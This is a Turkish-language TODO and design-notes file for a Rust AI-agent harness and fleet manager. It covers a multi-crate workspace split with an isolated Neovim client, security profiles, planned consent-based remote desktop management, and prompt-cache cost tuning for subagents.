# TODO & Tasarım Notları

## Durum (2026-11-27)

Son TODO güncellemesinden beri tamamlanan, ancak TODO maddesi olmayan işler:

- Plan izin modu (`/mode plan`, `--permission plan`, TUI'de Shift+Tab ile mod döngüsü).
- `mcp-serve --tools` filtresi (MCP olarak `subagent,fleet` ile kurulu).
- Ctl token kapsamında `fleet/tool` → `shell` için `exec` zorunluluğu ve tool allowlist.
- Audit log: IPv6 /64 ve global bütçeli ret birleştirme.

---

## Mimari Yeniden Yapılandırma: Multi-Crate Workspace & İzole Neovim Arayüzü (2026-12-02) — ÖNCELİKLİ

> **Güncel UI & Mimari Planı** (eski `ratatui` tabanlı TUI planı `T1`–`T6` ve `docs/opencode_tui_plan.md` **iptal edilmiştir**).
> Düşük RAM'li VM'lerde (ör. 3 GB) JS/Node ajan yükünü (~1 GB) hafif worker daemon'a ayırmak, derleme sürelerini düşürmek ve ~340 KB'lık TUI/REPL bakım yükünden kurtulmak için proje **multi-crate Cargo Workspace** yapısına bölünecek; `ratatui` TUI tamamen devre dışı bırakılıp ana etkileşimli istemci **izole Neovim (`NVIM_APPNAME`) + Rust state motoru** olarak kurulacaktır.

### Kesin Mimari Kararlar
- **Neovim forklanmayacak:** Sistemdeki mevcut `nvim` binary'si izole şekilde kullanılacak (C/LuaJIT/runtime bakım yükü yok).
- **`ratatui` TUI (`src/ui.rs`, ~167 KB) emekliye ayrılacak:** Eski `T1`–`T6` maddeleri iptal; `ratatui`, `crossterm`, `pulldown-cmark`, `syntect` ve `nucleo-matcher` bağımlılıkları kod tabanından temizlenecek.
- **REPL (`src/repl.rs`, ~173 KB) korunacak:** Neovim bulunmayan ortamlar, hızlı SSH oturumları ve `-p` (one-shot) otomasyon çağrıları için hafif yedek CLI olarak `client` crate'inde kalacak.
- **Web Paneli korunacak:** Mevcut `admin/http.rs` ve `admin/api.rs` altyapısı tarayıcı tabanlı RMM işleri (ileride noVNC/RDP, ağır envanter tabloları) için tutulacak.
- **Ana Etkileşimli İstemci → İzole Neovim (`NVIM_APPNAME=mini-harness`) + Rust State:** Hem yerel AI harness (chat, streaming, diff onayı) hem Fleet/Admin yönetimi (worker listesi, görevler, onay kuyruğu, uzak PTY shell) Neovim içine taşınacak.

### Hedef Cargo Workspace ve Binary Yapısı (1 lib + 4 binary)
| Crate / Binary | İçereceği Modüller | Amaç ve Özellikler |
|---|---|---|
| **`harness-core`** *(lib)* | `rpc.rs`, `tls.rs`, `fleet/{proto,identity,redact}.rs`, `tools/{mod,ls,read,edit,search,shell,ignore}.rs` | Ortak protokol, güvenlik (`WorkspaceGuard`, Ed25519) ve temel dosya/komut motoru. |
| **`worker-lite`** *(bin)* | `harness-core` + `fleet/worker.rs` (ACP & PTY kapalı) + `fleet/health.rs` | Düşük RAM'li VM'ler için ultra hafif ajan: `exec`, `push`/`pull`, sağlık metrikleri ve envanter. |
| **`worker`** *(bin)* | `worker-lite` + `fleet/pty.rs`, `acp/`, `backends/`, `mcp.rs` | Yerel ACP ajanları ve interaktif PTY shell (`shell-pty`) çalıştırabilen tam yetkili worker. |
| **`server`** *(bin)* | `harness-core` + `fleet/{server,audit,inventory,registry,runbooks,task_history,tokens}.rs` + `admin/*` | Merkezi fleet koordinatörü, RBAC, onay kuyruğu, görev geçmişi ve Web/HTTP API. |
| **`client`** *(bin)* | `harness-core` + `fleet/ctl.rs`, `acp/`, `backends/`, `session.rs`, `history.rs`, `settings.rs`, `tools/{subagent,subagent_pool,fleet,roles}.rs`, `repl.rs`, **`nvim_bridge.rs`** | Neovim ile stdio JSON-RPC konuşan headless harness + fleet istemcisi, `NVIM_APPNAME` launcher'ı ve yedek REPL. |

### İzole Neovim + Rust State Tasarım Özeti
- **Sıfır Çakışma (`NVIM_APPNAME`):** Minimal Lua dosyaları `include_str!` / `rust-embed` ile `client` binary'sine gömülür; sürüm/hash bazlı cache'e (`~/.cache/mini-harness/nvim-rt/`) çıkartılıp `NVIM_APPNAME=mini-harness nvim -u ~/.cache/mini-harness/nvim-rt/init.lua --cmd "set rtp^=~/.cache/mini-harness/nvim-rt"` ile başlatılır.
- **İletişim (`nvim-oxi` yok):** Mevcut `rpc.rs` (JSON-RPC 2.0 / NDJSON) kullanılır; Lua `vim.fn.jobstart({ "<client_exe>", "nvim-bridge", ... }, { rpc = false, ... })` ile Rust backend'ini başlatır.
- **Tek Yönlü State (Aptal View, Akıllı Backend):** Tüm state Rust'ta (`AppState`) yaşar. Lua yalnızca kullanıcı niyeti (`ui/action`) yollar; Rust hedef panellere satır + `extmark` highlight yamaları (`view/patch`, `view/toast`, `view/open_diff`, `view/open_term`) gönderir.
- **Gizli Buffer Mimarisi:** Paneller (`chat`, `workers`, `approvals`, `settings`, `logs`, uzak PTY/REPL) `buflisted = false`, `bufhidden = "hide"`, `buftype = "nofile"` / `"terminal"` ile pencere kapansa da bellekte güncellenmeye devam eder.
- **Native Neovim Yetenekleri:** Uzak PTY shell için `vim.fn.termopen({ "<client_exe>", "shell", worker_id })`, `edit` tool onayları için native `diffthis`, syntax highlighting için yerleşik Tree-sitter.

### Faz 1 — Cargo Workspace Bölünmesi ve Ratatui TUI Temizliği
- [x] **M1 — Cargo Workspace yapısını kur.** Kök `Cargo.toml`'u workspace'e çevir; `crates/harness-core`, `crates/worker` (`worker-lite` ve tam `worker` binary/feature ayrımıyla), `crates/server` ve `crates/client` yapısını oluştur. — ✅ tamamlandı (2026-12-03): 6 crate (`harness-core`, `harness-agent`, `worker`, `worker-lite`, `server`, `client`) + kök `mini_harness` facade.
- [x] **M2 — `ratatui` TUI'yi devre dışı bırak ve temizle.** `src/ui.rs` dosyasını ve TUI bağımlılıklarını (`ratatui`, `crossterm`, `pulldown-cmark`, `syntect`, `nucleo-matcher`) kod tabanından kaldır. — ✅ tamamlandı (2026-12-03): `src/ui.rs` ve `ratatui` kaldırıldı (`crossterm` yalnızca `crates/client` REPL için tutuldu).
- [x] **M3 — REPL'i `client` crate'ine taşı ve testleri doğrula.** `src/repl.rs`'yi `crates/client` altına taşı; `cargo build --workspace` ve mevcut tüm birim/entegrasyon testlerinin geçtiğini doğrula. — ✅ tamamlandı (2026-12-03): `crates/client/src/{repl,session}.rs` taşındı; 390 birim + 55 entegrasyon testi geçti.
- [x] **M4 — `worker-lite` bağımlılık izolasyonu.** `worker-lite` binary'sinin ACP/PTY (ve TUI) bağımlılığı içermediğini `cargo tree` ile doğrula. — ✅ tamamlandı (2026-12-03): `cargo tree -p worker-lite -e normal` sıfır `harness-agent`/`ratatui`/`crossterm`/`rcgen`/`tokio-tungstenite`.

### Faz 2 — `nvim_bridge` Protokolü ve Rust State Motoru
- [x] **N1 — `nvim_bridge.rs` state makinesi ve NDJSON döngüsü.** `crates/client/src/nvim_bridge.rs` altında tek yönlü `AppState` (aktif ACP oturumu, streaming geçmiş, worker envanteri, onay kuyruğu, model/reasoning, usage/cache, ayarlar) ve `rpc.rs` tabanlı stdio NDJSON RPC döngüsünü kur. — ✅ tamamlandı (2026-12-03): tek yönlü `UiActor` + `AppState`, 1 MiB NDJSON sınırı, münhasır stdout writer.
- [x] **N2 — RPC mesaj şemasını tanımla.** `Lua → Rust`: `ui/init`, `ui/action` (`send_prompt`, `cancel`, `approve`/`reject`, `switch_model`/role/mode, `drain_worker`/worker control, `open_shell`, panel toggle/refresh). `Rust → Lua`: `view/patch` (panel adı, satırlar, `extmark` highlight'ları), `view/toast`, `view/open_diff` (eski/yeni içerik + onay id), `view/open_term` (uzak PTY shell komutu). — ✅ tamamlandı (2026-12-03): tam JSON-RPC 2.0 şema ve hata kodları (`-32700`, `-32600`, `-32602`, `-32001`, `-32002`).
- [x] **N3 — İstemci akışlarını `AppState`'e bağla.** Mevcut `session.rs`, `fleet/ctl.rs` ve `admin/api.rs` istemci akışlarını `AppState` olay/aksiyon döngüsüne entegre et. — ✅ tamamlandı (2026-12-03): `session.rs` streaming/diff onayları, `fleet/ctl.rs` worker listesi ve line-based shell bağlı; headless Neovim + sahte ACP E2E geçti.

### Faz 3 — Gömülü Lua Runtime ve `NVIM_APPNAME` Launcher
- [x] **N4 — Minimal Lua runtime modülleri.** `crates/client/nvim/` altında `init.lua` (izole ayarlar, temel keymap'ler, `nvim-bridge` başlatıcı), `rpc.lua` (`jobstart` + NDJSON satır ayrıştırıcı/gönderici), `panels.lua` (`buflisted=false`, `bufhidden="hide"` gizli buffer yöneticisi: `chat`, `workers`, `approvals`, `settings`, `logs`, `term`) ve `diff.lua` (native `diffthis` onay görünümü) dosyalarını oluştur. — ✅ tamamlandı (2026-12-03): `crates/client/nvim/{init,rpc,panels,diff}.lua` oluşturuldu ve `nvim --headless` ile doğrulandı.
- [x] **N5 — Lua gömme ve `NVIM_APPNAME` launcher.** Lua dosyalarını `include_str!` / `rust-embed` ile `client` binary'sine göm; sürüm/hash bazlı `~/.cache/mini-harness/nvim-rt/` çıkarımı ve `NVIM_APPNAME=mini-harness` ile başlatan `client ui` (veya varsayılan etkileşimli) launcher alt komutunu ekle. — ✅ tamamlandı (2026-12-03): `nvim_launcher.rs` (`include_str!`, 0700 cache, `--clean -i NONE`, `NVIM_APPNAME=mini-harness`), `client` ve `mini_harness` altına `ui` & `nvim-bridge` eklendi.

### Faz 4 — Yeni Mimari Sonrası Öncelikli Devam Sırası (Aşağıdaki Bölümlere Referans)
Yeni multi-crate + Neovim mimarisi oturduktan sonra sırayla ele alınacak kritik açık maddeler:
- **Kullanılabilirlik & Pratik Güvenlik:** `U1`, `U4`, `U5`, `U6`, `U7`, `U8`, `U11`
- **Kritik Hatalar / Pürüzler:** `D7`, `D4`, `D8`, `D3`
- **Prompt Cache & Subagent Optimizasyonu:** `C11`, `C12`, `C13`, `C15`
- **Güvenlik & RMM:** `G14`, `G15`, `R1–R12`

---

## Kullanılabilirlik & Pratik Güvenlik (2026-11-27) — ÖNCELİKLİ

Kullanıcı geri bildirimi: güvenlik katmanları projeyi kullanılmaz hale getirdi (çok bayrak, her şey varsayılan kapalı, sessiz `denied`/`unauthorized`, ayarlar sadece CLI'dan). Hedef: makul temel güvenlik + otomasyon/yardımcılar + web panelinden ayar yönetimi. G5–G15 bu maddelerden sonra, bu çerçeveye uydurularak yapılmalı.

### Değişmeyecek temel (taban güvenlik)
Sırlar hash'li ve log'a yazılmaz; admin paneli varsayılan loopback; loopback dışı dinlemede TLS; agent sınırsız token açamaz (G13/G16 kuralı); audit log açık. Geri kalan her şey profile/ayara bağlı ve varsayılanı kullanışlı olmalı.

- [x] **U1 — Güvenlik profilleri.** `serve --profile dev|lan|internet` (settings'ten de seçilebilir): tek seçimle tutarlı varsayılanlar. `dev`: loopback, legacy token açık, worker onayı ve step-up kapalı. `lan`: aktivasyon token'ı, onay opsiyonel. `internet`: TLS zorunlu, legacy kapalı, onay açık, rate limit açık. Açılışta tek satırlık "etkin güvenlik ayarları" özeti.
- [x] **U2 — Web panelinden sunucu ayarları.** Ayarlar sayfası: `require_worker_approval`, `disable_legacy_worker_token`, `admin_agent_autoapprove`, `max_acp`, step-up süresi, shell kaydı, audit saklama, token varsayılan TTL'leri vb. Çalışırken değişir, `settings.json`'a yazılır; restart isteyenler işaretli. Sadece güvenliği *düşüren* değişiklikler step-up + audit ister.
- [ ] **U3 — Worker ayarlarını panelden yönetme.** Worker `--managed` ile başlarsa izin modu (`ask/auto-read/auto-all`), `allow-remote-shell/upload/control`, `max-tasks`, tag'ler panelden değiştirilebilir ve worker'da kalıcı olur (yeniden başlatma gerekmeden). Worker'ın yerel üst sınırı (ör. `--max-permission auto-all`) aşılamaz; G14 politika dosyası gelince o tavan olur.
- [ ] **U4 — Tek komutla worker kurulumu.** `mini_harness worker install --server X --activation-token Y [--full]`: binary'yi `/usr/local/bin`'e koyar, systemd unit yazar (`Restart=always`, exit 75), kimlik dosyasını `/var/lib/mini_harness/`'e alır, ilk bağlantıdan sonra token'ı siler. Panelde "Worker ekle" → hazır kopyala-yapıştır komut (profil seçimli: kısıtlı / tam yetki VM). `worker uninstall` da olsun.
- [x] **U5 — `serve init` sihirbazı + config dosyası.** `mini_harness serve init`: admin/ctl token üretir (0600 dosya), istenirse TLS sertifikası üretir, `serve.toml` yazar; sonra `mini_harness serve` argümansız çalışır. Uzun CLI bayrak listeleri yerine config dosyası (CLI bayrakları override eder).
- [ ] **U6 — `fleet login` / profil.** `mini_harness fleet login --server X` token'ı ve sunucuyu yerel config'e (0600) kaydeder; sonra `fleet list/exec` env değişkeni olmadan çalışır. Birden çok sunucu için isimli profiller.
- [ ] **U7 — Yol gösterici hata mesajları.** Worker sadece kodu basıyor (`authentication failed (unauthorized)`); sunucu mesajını ve çözümü de göster: ör. "worker id Ed25519 kimliğine bağlı → `--identity-file` kullan", "exec `ask` modunda reddedildi → panelden onayla veya `--permission auto-all`", "token tükendi → panelden yeni aktivasyon token'ı". Panelde de aynı açıklamalar.
- [ ] **U8 — `ask` modunda exec onayı panele düşsün.** Şu an `fleet exec` / panel exec `ask` modunda anında `denied` (`worker.rs` "non-interactive mode"). F18 onay kuyruğuna yönlendir: panelde onayla/reddet, zaman aşımında reddet.
- [x] **U9 — Step-up/onay sürtünmesini azalt.** Step-up süresi ayarlanabilir ("bu oturum boyunca hatırla"), tek kullanıcılı `dev` profilinde kapalı. Aynı işlem tekrarında tekrar sormasın.
- [x] **U10 — Panelden token/worker yardımcıları.** Hazır şablonlar: "salt-okunur ctl", "tam ctl (süreli)", "CI token'ı (exec, tag:ci)"; tek tıkla oluştur + kopyala. Süresi yaklaşan token'lar için uyarı ve tek tıkla yenile.
- [x] **U11 — PROXY protocol desteği (playit vb. tüneller).** Fleet ve admin dinleyicilerinde PROXY v1/v2 başlığı → gerçek istemci IP'si `peer` olur (giriş kilidi, shell ticket IP bağı, audit). Yalnızca `--proxy-protocol-from <cidr>` listesindeki kaynaklardan kabul; listedeki kaynaktan başlıksız ya da liste dışından başlıklı bağlantı reddedilir. Başlık için kısa zaman aşımı + boyut sınırı. v1/v2/sahte/eksik/bozuk başlık testleri.

---

## Uzak Masaüstü & Şirket İçi PC Yönetimi (RMM yönü, 2026-11-28)

Hedef: fleet'in şirket laptop/masaüstüleri için uzaktan yönetim aracı (RMM) olarak da kullanılabilmesi. Temel ilke: kullanılabilir varsayılanlar (bkz. U1 profilleri), çalışanın ekranına erişimde şeffaflık.

### Uzak erişim
- [ ] **R1 — `fleet forward` (TCP port yönlendirme).** `mini_harness fleet forward <worker> <uzak_port> [--local <port>]` → fleet bağlantısı içinden tünel; RDP (3389), VNC (5900), SSH, worker'daki web arayüzleri. Worker'da `--allow-port-forward <port listesi>` (profil ile varsayılan), her tünel audit'li, panelden listele/kapat. Panelde worker sayfasında "Port aç" düğmesi + hazır bağlantı komutu.
- [ ] **R2 — Panelde tarayıcı içi VNC (noVNC).** VNC'yi WebSocket üzerinden R1 tüneline bağla; shell gibi ticket'lı, kayıt opsiyonel.
- [ ] **R3 — Tarayıcı içi RDP (opsiyonel, ağır).** Guacamole `guacd` benzeri ara katman ya da harici guacd entegrasyonu.
- [ ] **R4 — Kullanıcı oturumuna ekran erişimi + onay.** Worker servis olarak çalışırken aktif masaüstü oturumuna bağlanma (Windows: oturum yardımcısı süreç; Linux: X11/Wayland). Profile bağlı: çalışana "IT destek bağlanmak istiyor — izin ver/reddet" penceresi, bağlıyken ekranda görünür gösterge, oturum sonunda bildirim. Gözetimsiz erişim yalnızca açıkça etkinleştirilmiş cihazlarda.

### Platform
- [ ] **R5 — Windows worker.** Derleme + test; Windows servisi olarak kurulum (U4'ün Windows karşılığı), PowerShell exec, Windows yolları/izinleri için workspace guard, sandbox yerine kısıtlı kullanıcı.
- [ ] **R6 — macOS worker.** launchd kurulumu; ekran erişimi için Screen Recording/Accessibility izin akışı.

### Yönetim özellikleri
- [ ] **R7 — Envanter.** Donanım (CPU/RAM/disk/seri no), işletim sistemi sürümü, kurulu yazılımlar, son açılış, oturum açan kullanıcı; panelde filtrelenebilir tablo + dışa aktarma.
- [ ] **R8 — Yazılım dağıtımı / betik kütüphanesi.** Runbook'ların (F-serisi) üzerine: paket kur/kaldır (winget/apt/brew), zamanlanmış görevler, offline cihaza kuyruk (bağlanınca çalışsın).
- [ ] **R9 — Güncelleme durumu.** OS güncelleme eksikleri, worker'ın kendini güncellemesi (imzalı binary).
- [ ] **R10 — Gruplar ve yetki devri.** Departman/lokasyon grupları (tag üzerine), ekip başına kısıtlı panel rolü (ör. destek ekibi sadece kendi grubuna ekran erişimi).
- [ ] **R11 — Şirket kimliği (SSO).** Panel girişi için OIDC/Azure AD/Google Workspace; çalışan cihazı ↔ kullanıcı eşleşmesi.

### Hukuki / şeffaflık (KVKK)
- [ ] **R12 — Çalışan bilgilendirmesi.** Ekran erişimi ve kayıt için aydınlatma metni gösterimi, erişim/oturum kayıtlarının saklama süresi ayarı, çalışanın kendi cihazına yapılan erişimleri görebileceği yerel log. Varsayılan: ekran erişimi onaylı, kayıt kapalı.

---

## TUI & REPL: `/model` ve `/reason` Birleştirme / Kaldırma

- [x] TUI ve REPL tarafında `/model` ve `/reason` komutları birleştirilecek **veya** TUI'deki `Ctrl+P` model + reasoning seçicisi (sağ/sol yön tuşlarıyla reasoning seçimi) tek standart akış haline getirilip `/model` ve `/reason` komutları kaldırılacak. — ✅ tamamlandı (2026-11-28): `/model <num|id|backend/model> [reasoning]` tek komut (argümansız çağrı reasoning'i de gösterir); `/reason`/`/reasoning`/`/effort` komut listesinden kaldırıldı (yazılırsa göç ipucu verir); TUI'de Ctrl+P tek standart akış olarak korundu.
- Etkilenecek yerler: `src/ui.rs`, `src/repl.rs` (yardım metinleri, slash komut listesi/autocomplete ve dokümantasyon dahil).

---

## ~~OpenCode Tarzı TUI Yeniden Tasarımı (2026-11-28)~~ — İPTAL EDİLDİ (2026-12-02)

> **İptal edildi:** `ratatui` tabanlı TUI (`src/ui.rs`, `T1`–`T6` ve `docs/opencode_tui_plan.md`) emekliye ayrılmıştır. Güncel UI ve multi-crate mimari planı için yukarıdaki **"Mimari Yeniden Yapılandırma: Multi-Crate Workspace & İzole Neovim Arayüzü (2026-12-02)"** (`M1`–`M4`, `N1`–`N5`) bölümüne bakın.

---

## Prompt Cache Analizi (koddan tahmin, 2026-11-26)

> Harness LLM API'sini doğrudan çağırmıyor; cache'i `claude-agent-acp` / `agy acp` alt süreçleri yönetiyor.
> Harness'ın etkisi **dolaylı**: hangi tool şemalarını verdiği, ne zaman yeni session/process açtığı,
> prompt'a neyi hangi sırayla eklediği ve model/reasoning'i oturum ortasında değiştirip değiştirmediği.
> Aşağıdaki oranlar **token ağırlıklı input cache-read oranı** tahminidir; ölçüm yok (bkz. C1).

### Olumlu tasarım kararları (cache dostu)
- `tool_schemas()` statik `json!` listesi; serde_json `BTreeMap` → key sırası deterministik. MCP tool listesi tüm session'larda byte-byte aynı (~4k token).
- `STRICT_TOOLS_DIRECTIVE` ve `[Remote workspace notice]` sadece ilk user mesajına ekleniyor, sabit metin → system/tools prefix'ini bozmuyor.
- Remote modda neutral cwd `ws_<hash(client_cwd)>` (fleet'te `fleet_<hash>/ws_<hash>`) → aynı workspace için system prompt'taki cwd stabil.
- Native `session/load` destekleniyorsa replay yerine agent'ın kendi geçmişi yükleniyor → prefix korunuyor.

### Senaryo bazlı tahmini hit oranları (Claude backend)
| Senaryo | Tahmin | Neden |
|---|---|---|
| Ana session, ardışık turn'ler (TTL içinde, bol tool çağrısı) | **%85–95** | Agentic loop'ta her tool round-trip önceki prefix'i okur. |
| Ana session, turn'ler arası >5 dk boşluk | **%60–80** | Her turn'ün ilk çağrısı tam miss (5 dk TTL), sonraki tool round'ları hit. |
| Yeni session'ın ilk çağrısı (aynı cwd/model ile yakın zamanda başka session varsa) | **%50–70** | `tools` bloğu (built-in + mini-harness MCP) önde ve aynı → hit; system prompt'taki env/git status farklıysa oradan sonrası miss. |
| `/model` veya Ctrl+P ile model değişimi sonrası ilk çağrı | **~%0** | Cache model başına; tüm geçmiş yeniden yazılır (1.25x maliyet). |
| `/reason` (thinking budget) değişimi sonrası | **%20–40** | Anthropic'te thinking parametresi değişimi messages cache'ini düşürür, tools/system kalır. |
| Subagent `run` (her çağrı yeni process + yeni session) | **%60–85** | Kısa görevlerde ilk çağrının miss'i baskın; farklı `cwd` verilirse system prompt farklı. |
| Paralel `background=true` subagent fan-out (N adet aynı anda) | **ilk çağrıda ~%0–tools kadar** | Cache ancak ilk yanıt başladıktan sonra okunabilir; N eşzamanlı cache write. |
| `advise` (her çağrı yeni ephemeral session, `disable_mcp: true`) | **%0–40** | Tool seti ana session'dan farklı (MCP yok) → tools prefix'i paylaşılmaz; tek atış. Varsayılan backend `agy`. |
| `/compact` | **~%0** (summarizer) + yeni session ilk turn miss | Ephemeral summarizer'a 60k char'a kadar transcript; ardından yeni session + replay. |
| JSONL replay ile resume (`session/load` yoksa) | ilk turn **miss**, sonra normal | 12k char replay ilk mesaja ekleniyor. |
| agy / Gemini backend | **%40–75, değişken** | Implicit caching, garantisiz, min. prefix eşiği var; harness kontrol edemiyor. |

**Genel tahmin:** Tipik interaktif kullanımda (Claude, birkaç subagent, ara sıra model değişimi) **~%70–85**.
En büyük kayıplar: model/reasoning değişimi, kısa ömürlü subagent/advisor session'ları ve paralel fan-out.

### Cache / maliyet ile ilgili eksikler
- [x] **C1 — Usage/cache telemetrisi yok.** `session/prompt` yanıtındaki ve `session/update` içindeki usage alanları (ACP unstable usage / `_meta`) hiç parse edilmiyor. `input/cache_read/cache_write/output` token'ları toplanıp TUI status bar'ında, `/stats` komutunda ve admin panelde (session + subagent bazında) gösterilmeli. Bu yapılmadan yukarıdaki oranlar doğrulanamaz. — 🟡 kısmen (2026-11-27): `session/prompt` usage (camel/snake/`_meta.quota`) + `usage_update` (ctx/cost) parse ediliyor, session bazında toplanıyor; TUI status bar + TUI/REPL `/stats` (`/usage`) cache hit % gösteriyor. Admin panel ve subagent bazlı gösterim yapılmadı. agy ve claude-agent-acp 0.112.0 gerçek payload'larıyla doğrulandı. — ✅ (2026-12-03): DeepSeek/OpenAI/OpenCode cache alanları da parse ediliyor; `UsageTracker` ile session + subagent toplamları REPL `/stats` ve admin `GET /api/stats` içinde (süreç-içi; `serve` köprüsünden geçen istemci oturumları sayılmaz; web paneli görünümü yok). TUI emekli edildi.
- [x] **C2 — Built-in tool'lar şemadan çıkarılmıyor, sadece permission'da reddediliyor.** `allow_agent_tools=false` iken Claude Code'un ~15 built-in tool şeması her istekte gidiyor (~10–15k token, cache-read olarak bile ücretli) ve model reddedilen çağrılarla ekstra round-trip harcıyor. `session/new` `_meta` üzerinden `disallowedTools`/tool listesi kısıtlama desteği araştırılmalı (`claude-agent-acp` seçenekleri). — ✅ tamamlandı (2026-11-27): strict modda claude backend'lerine `session/new`/`session/load` `_meta.claudeCode.options.tools=["ToolSearch"]` gönderiliyor. Ölçüm (ilk turn): varsayılan 29.5k, `tools: []` 190k (ToolSearch kalkınca tüm MCP şemaları inline!), `["ToolSearch"]` 11.6k token.
- [x] **C3 — Strict mod `fs/read_text_file`'ı engellemiyor.** `handle_fs_read` / `handle_fs_write` `allow_agent_tools` kontrol etmiyor; permission istemeyen built-in okuma yolu strict modu deliyor (workspace guard'ı yine de var). Ya `clientCapabilities.fs` strict modda kapatılmalı ya da handler'larda kontrol edilmeli. (Kapatmak aynı zamanda tool/system prompt'unu da sadeleştirebilir.) — ✅ tamamlandı (2026-11-27)
- [x] **C4 — Model değişiminde uyarı yok.** `/model` / Ctrl+P sonrası "cache sıfırlanacak, sonraki istek tam fiyat" bilgisi gösterilmeli; uzun bağlamlarda onay istenebilir. Reasoning değişimi için de benzer not. — ✅ tamamlandı (2026-11-27): onay istenmiyor, tek satırlık bildirim.
- [x] **C5 — Advisor her çağrıda soğuk başlıyor.** Aynı subagent içindeki advisor çağrıları için session tekrar kullanılmalı (budget kadar tek session), ya da en azından ana session ile aynı tool setini (`disable_mcp`) kullanarak tools prefix'i paylaşılmalı. — ✅ tamamlandı (2026-11-27): tek advisor session, lazy açılır, run bitince Drop/`AdvisorRuntime::shutdown` ile kapanır; tools seti (`disable_mcp`) değişmedi
- [x] **C6 — Subagent session'ları kısa ömürlü.** `resume_session` için process kapanıyor, devam ederken yeniden spawn + (load yoksa) replay. TTL içinde aynı subagent'a devam edilecekse process'i belirli süre (örn. 5 dk idle) havuzda tutmak değerlendirilmeli. — ✅ tamamlandı (2026-11-27)
- [x] **C7 — Paralel fan-out cache'i ısıtmıyor.** Birden fazla `background=true` subagent aynı backend/model/cwd ile başlatılıyorsa ilkinin ilk yanıtı gelene kadar diğerlerini kısa süre (stagger) bekletme opsiyonu. — ✅ tamamlandı (2026-11-27)
- [x] **C8 — Subagent `cwd` parametresi system prompt'u değiştiriyor.** Mümkünse subagent'ları workspace root'ta açıp alt dizini prompt içinde belirtmek (opsiyonel davranış) prefix paylaşımını artırır. — ✅ tamamlandı (2026-11-27)
- [x] **C9 — `/compact` maliyeti.** Summarizer ayrı ephemeral session (soğuk) + 60k char transcript. Native destek varsa agent'ın kendi compact'ini (ör. Claude Code `/compact` komutu prompt olarak) kullanma opsiyonu; summarizer için ucuz model varsayılanı (`compact_model`) dokümante edilmeli. 120 s sabit timeout ayarlanabilir olmalı. — 🟡 kısmen (2026-11-27): `compact_timeout_secs` (varsayılan 120, 10..3600) ve `compact_model` help'te dokümante; native Claude `/compact` kullanımı TODO olarak bırakıldı. — ✅ (2026-12-03): `native_compact` ayarı (`/settings compact native on|off`, varsayılan kapalı); claude backend'lerinde `/compact` aktif oturuma aynen gönderilir, hata/zaman aşımında özetleyiciye döner. Gerçek `claude-agent-acp` ile canlı doğrulanmadı.
- [x] **C10 — Advisor prompt öneki dinamik.** `[Advisor enabled] ... {max_calls} ... ({backend}/{model})` user mesajının en başında; şu an zararsız (messages kısmında) ama ileride system prompt'a taşınırsa cache'i bölmemesi için sabit tutulmalı. — ✅ tamamlandı (2026-11-27)
- [x] **C11 — Sıcak süreç havuzu (görevler arası).** Havuz şu an sadece aynı `session_id`'ye `resume_session` için kullanılıyor (`subagent_pool::pool_key` son alanı session id). Anahtarı backend+model+reasoning+cwd+izin yap; yeni görev canlı süreçte `session/new` ile yeni oturum açsın (spawn + `initialize` + MCP kurulumu atlanır). Boşta süre/adet sınırı ayarlanabilir. — ✅ (2026-12-03): `ProcPool` (backend/model/reasoning/cwd/izin/cfg_hash), idle TTL, havuz boyutu ve `max_sessions_served` geri dönüşümü. `min_warm` yok.
- [x] **C12 — Bir süreçte çoklu oturum.** Aynı backend/model'deki paralel işçiler tek ACP sürecinde ayrı oturumlar olarak çalışsın; slot sayımı süreç değil oturum bazlı olsun (süreç başına üst sınır ile). — ✅ (2026-12-03): oturum bazlı slot, `sessionId` yönlendirme; varsayılan sınır claude=4, opencode=4, agy=1, custom=1. Gerçek backend'lerde çoklu oturum canlı doğrulanmadı.
- [x] **C13 — Ortak havuz + ortak bütçe (iç içe subagent'lar).** Alt seviyelerin (`neon` yönetici → `hydrogen` işçiler) `subagent` çağrıları kendi MCP süreçlerinden yeni ACP açıyor; kökün havuzunu/limitini görmüyorlar. Çağrıları kök harness'a ilet (ebeveyn MCP kanalı veya yerel soket): tek havuz, tek ACP bütçesi, limit dolunca hata yerine kuyruk; ağaç boyunca toplam usage raporu. — ✅ (2026-12-03): `tools/subagent_broker.rs` (Unix soket 0600/dizin 0700, 128-bit token, görev ağacı, usage roll-up, iptal, ulaşılamazsa yerel çalıştırma). Limitler: `MINI_HARNESS_BROKER_MAX_TASKS`/`_MAX_TOKENS` (0=sınırsız), `_MAX_CONCURRENT` (8). Havuzlanan süreçlere `MINI_HARNESS_PARENT_TASK` verilmez (havuz anahtarını bozardı); bu süreçlerdeki harici MCP çağrıları derinlik bazlı ayrı kuyruğa girer. `broker/progress` akışı ve Windows desteği yok.
- [x] **C14 — Yönetici işçiyi yeniden kullansın.** Yönetici rolü (ör. neon) için sistem talimatı/rol ayarı: aynı işçiye ardışık işlerde `resume_session` kullan, yeni işçiyi sadece paralellik gerektiğinde aç. Sonuçta hangi işçinin kaç tur çalıştığı raporlansın. — ✅ (2026-12-03): designer (`manager` takma adı) için sabit yeniden kullanım direktifi; `worker_turns` raporu. Token/tur eşiğinde döndürme yok.
- [x] **C15 — Proje önyüklemesi (primer) + oturum çatallama.** Bir projede ilk ajan projeyi "yüklüyor" (CLAUDE.md/GEMINI.md, dosya okumaları, yapı keşfi); her yeni kodlama subagent'ı bunu sıfırdan tekrarlıyor. İki katman:
  - **(a) Sabit önek (önce bu, ucuz):** proje için bir kez üretilen *primer* (mimari özeti, dizin haritası, kurallar, sık kullanılan dosyaların kısa özeti; graphify `GRAPH_REPORT.md` kaynak olabilir) dosyaya yazılır (`.mini_harness/primer.md`, içerik hash'li). Her subagent prompt'u bayt-bayt aynı primer ile başlar, göreve özel kısım sonra gelir → sağlayıcı prompt cache'i (Claude 5 dk/1 sa, Gemini implicit) süreçler arası bile isabet eder. Primer, kaynak hash'i değişince yeniden üretilir; `/primer refresh`. Cache isabeti C1 telemetrisiyle doğrulanmalı.
